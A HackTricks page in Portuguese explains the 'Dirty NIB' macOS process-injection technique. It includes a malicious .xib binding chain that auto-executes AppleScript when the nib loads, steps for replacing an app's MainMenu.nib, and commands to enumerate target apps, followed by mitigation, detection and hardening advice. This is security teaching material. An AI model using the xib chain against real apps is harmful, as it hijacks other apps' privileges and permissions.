# <span class="translation-source-anchor" id="macos-dirty-nib"></span>NIB malicioso no macOS

{{#include ../../../banners/hacktricks-training.md}}

NIB malicioso refere-se ao abuso de arquivos Interface Builder (.xib/.nib) dentro de um pacote de app macOS assinado para executar lógica controlada pelo invasor dentro do processo-alvo, herdando assim seus direitos e permissões do TCC. Esta técnica foi documentada originalmente por xpn (MDSec) e, mais tarde, generalizada e significativamente ampliada pela Sector7, que também abordou as mitigações da Apple no macOS 13 Ventura e no macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Para informações básicas e análises aprofundadas, consulte as referências ao final.

> Em resumo
> • Antes do macOS 13 Ventura: substituir o MainMenu.nib de um pacote (ou outro nib carregado na inicialização) podia realizar de forma confiável a injeção de processos e, muitas vezes, a escalada de privilégios.  
> • Desde o macOS 13 (Ventura), com melhorias no macOS 14 (Sonoma): a verificação profunda na primeira inicialização, a proteção de pacotes, as Restrições de Inicialização e a nova permissão do TCC “Gerenciamento de Apps” impedem, em grande parte, que apps não relacionados adulterem nibs após a inicialização. Os ataques ainda podem ser viáveis em casos específicos (por exemplo, ferramentas do mesmo desenvolvedor modificando os próprios apps ou terminais aos quais o usuário concedeu acesso ao Gerenciamento de Apps/Acesso Total ao Disco).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>O que são arquivos NIB/XIB

Arquivos Nib (abreviação de NeXT Interface Builder) são grafos de objetos de interface serializados, usados por apps AppKit. O Xcode moderno armazena arquivos XML .xib editáveis, que são compilados em .nib durante a compilação. Um app típico carrega sua interface principal por meio de `NSApplicationMain()`, que lê a chave `NSMainNibFile` do Info.plist do app e instancia o grafo de objetos em tempo de execução.

Pontos-chave que possibilitam o ataque:
- O carregamento de NIB instancia classes Objective‑C arbitrárias sem exigir que elas estejam em conformidade com NSSecureCoding (o carregador de nib da Apple recorre a `init`/`initWithFrame:` quando `initWithCoder:` não está disponível).
- Os Cocoa Bindings podem ser abusados para chamar métodos durante a instanciação dos nibs, inclusive por meio de chamadas encadeadas que não exigem interação do usuário.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Processo de injeção de NIB malicioso (perspectiva do invasor)

O fluxo clássico anterior ao Ventura:
1) Criar um .xib malicioso
- Adicionar um objeto `NSAppleScript` (ou outras classes “gadget”, como `NSTask`).
- Adicionar um `NSTextField` cujo título contenha o payload (por exemplo, AppleScript ou argumentos de comando).
- Adicionar um ou mais objetos `NSMenuItem` conectados por bindings para chamar métodos no objeto-alvo.

2) Acionamento automático sem cliques do usuário
- Usar bindings para definir o alvo/seletor de um item de menu e, em seguida, invocar o método privado `_corePerformAction` para que a ação seja executada automaticamente quando o nib for carregado. Isso elimina a necessidade de o usuário clicar em um botão.

Exemplo mínimo de uma cadeia de acionamento automático dentro de um .xib (abreviado para maior clareza):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Isso permite a execução de AppleScript arbitrário no processo-alvo durante o carregamento do nib.<sup>[[1]](#references)</sup> Cadeias avançadas podem:
- Instancie classes AppKit arbitrárias (por exemplo, `NSTask`) e chame métodos sem argumentos, como `-launch`.
- Chame seletores arbitrários com argumentos de objeto usando o truque de vinculação acima.
- Carregue AppleScriptObjC.framework para fazer a ponte para Objective‑C e até mesmo chamar APIs C selecionadas.
- Em sistemas mais antigos que ainda incluem Python.framework, faça a ponte para Python e use `ctypes` para chamar funções C arbitrárias (pesquisa da Sector7).<sup>[[2]](#references)</sup>

3) Substitua o nib do app
- Copie target.app para um local com permissão de gravação, substitua, por exemplo, `Contents/Resources/MainMenu.nib` pelo nib malicioso e execute target.app. Antes do Ventura, após uma avaliação única do Gatekeeper, as inicializações subsequentes faziam apenas verificações superficiais de assinatura; por isso, recursos não executáveis (como .nib) não eram validados novamente.

Exemplo de payload em AppleScript para um teste visível:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Proteções modernas do macOS (Ventura/Monterey/Sonoma/Sequoia)

A Apple introduziu várias medidas de mitigação sistêmicas que reduzem drasticamente a viabilidade do Dirty NIB no macOS moderno:<sup>[[2]](#references)</sup>
- Verificação aprofundada na primeira inicialização e proteção do bundle (macOS 13 Ventura)
  - Na primeira execução de qualquer app (em quarentena ou não), uma verificação aprofundada da assinatura abrange todos os recursos do bundle. Depois disso, o bundle fica protegido: somente apps do mesmo desenvolvedor (ou explicitamente autorizados pelo app) podem modificar seu conteúdo. Outros apps precisam da nova permissão TCC “Gerenciamento de Apps” para gravar no bundle de outro app.
- Restrições de inicialização (macOS 13 Ventura)
  - Não é possível copiar apps do sistema ou incluídos pela Apple para outro local e executá-los; isso inviabiliza a abordagem de “copiar para /tmp, corrigir e executar” para apps do sistema operacional.
- Melhorias no macOS 14 Sonoma
  - A Apple reforçou o Gerenciamento de Apps e corrigiu vulnerabilidades conhecidas (por exemplo, CVE‑2023‑40450) apontadas pela Sector7. Python.framework foi removido anteriormente (macOS 12.3), interrompendo algumas cadeias de escalação de privilégios.
- Alterações no Gatekeeper/Quarantine
  - Para uma discussão mais ampla sobre o Gatekeeper, a procedência e as alterações na avaliação que afetaram esta técnica, consulte a página indicada abaixo.

> Implicações práticas
> • No Ventura ou posterior, geralmente não é possível modificar o .nib de um app de terceiros, a menos que seu processo tenha a permissão de Gerenciamento de Apps ou seja assinado com o mesmo Team ID do alvo (por exemplo, ferramentas de desenvolvimento).  
> • Conceder permissão de Gerenciamento de Apps ou Acesso Total ao Disco a shells/terminais efetivamente reabre essa superfície de ataque para qualquer código que possa ser executado no contexto desse terminal.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Como lidar com as restrições de inicialização

As restrições de inicialização impedem a execução de muitos apps da Apple a partir de locais não padrão a partir do Ventura. Se você dependia de fluxos de trabalho anteriores ao Ventura, como copiar um app da Apple para um diretório temporário, modificar `MainMenu.nib` e executá-lo, espere que isso falhe no macOS 13.0 ou posterior.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Enumerar alvos e nibs (útil para pesquisa / sistemas legados)

- Localize apps cuja interface é conduzida por nibs:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Encontre recursos nib candidatos dentro de um bundle:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Valide profundamente as assinaturas de código (a validação falhará se você tiver adulterado recursos e não os tiver assinado novamente):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Observação: nas versões modernas do macOS, a proteção de bundles/TCC também impedirá que você grave no bundle de outro app sem a autorização adequada.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Dicas de detecção e DFIR

- Monitoramento da integridade de arquivos dos recursos do bundle
  - Monitore alterações de mtime/ctime em `Contents/Resources/*.nib` e em outros recursos não executáveis de apps instalados.
- Logs unificados e comportamento de processos
  - Monitore a execução inesperada de AppleScript dentro de apps com interface gráfica e processos que carreguem AppleScriptObjC ou Python.framework. Exemplo:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Avaliações proativas
  - Execute periodicamente `codesign --verify --deep` nos apps críticos para garantir que os recursos permaneçam intactos.
- Contexto de privilégios
  - Audite quem/o que tem acesso a “Gerenciamento de Apps” do TCC ou Acesso Total ao Disco (especialmente terminais e agentes de gerenciamento). Remover essas permissões de shells de uso geral impede que adulterações no estilo Dirty NIB sejam reativadas trivialmente.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Reforço das defesas (desenvolvedores e equipes de defesa)

- Prefira interfaces programáticas ou limite o que é instanciado a partir de nibs. Evite incluir classes poderosas (por exemplo, `NSTask`) em grafos de nibs e evite vínculos que invoquem indiretamente seletores em objetos arbitrários.
- Adote o runtime reforçado com Validação de Bibliotecas (já padrão em apps modernos). Embora isso não impeça, por si só, a injeção de nibs, bloqueia o carregamento fácil de código nativo e força os invasores a usar cargas úteis apenas de script.
- Não solicite nem dependa de permissões amplas de Gerenciamento de Apps em ferramentas de uso geral. Se o MDM exigir o Gerenciamento de Apps, isole esse contexto dos shells controlados pelo usuário.
- Verifique regularmente a integridade do bundle do seu app e faça com que os mecanismos de atualização restaurem automaticamente os recursos do bundle.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Leituras relacionadas no HackTricks

Saiba mais sobre Gatekeeper, quarentena e alterações de proveniência que afetam esta técnica:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [xpn – DirtyNIB (artigo original com exemplo do Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Trazendo a injeção de processos para o campo de visão: explorando todos os apps do macOS usando arquivos nib (5 de abril de 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
